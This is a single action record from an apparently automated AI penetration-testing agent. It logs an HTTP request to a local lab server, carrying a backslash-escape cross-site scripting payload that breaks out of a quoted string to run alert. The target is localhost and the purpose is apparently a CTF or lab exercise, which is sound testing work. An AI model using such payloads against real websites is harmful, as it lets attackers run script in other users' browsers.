# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造反斜杠逃逸payload验证HTTP响应中闭合引号是否成功

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, confirm \" escape bypass works and alert(\\x58\\x53\\x53) appears in executable script context","directly_call_identifier":"backslash_escape_payload_http_verify","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"alert","method":"GET","query-params":"name=\\\";alert(\\\"\\\\x58\\\\x53\\\\x53\\\")//","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32778/page"},"human_readable_thought":"构造反斜杠逃逸payload验证HTTP响应中闭合引号是否成功","identifier":"test_backslash_escape_payload"}
```

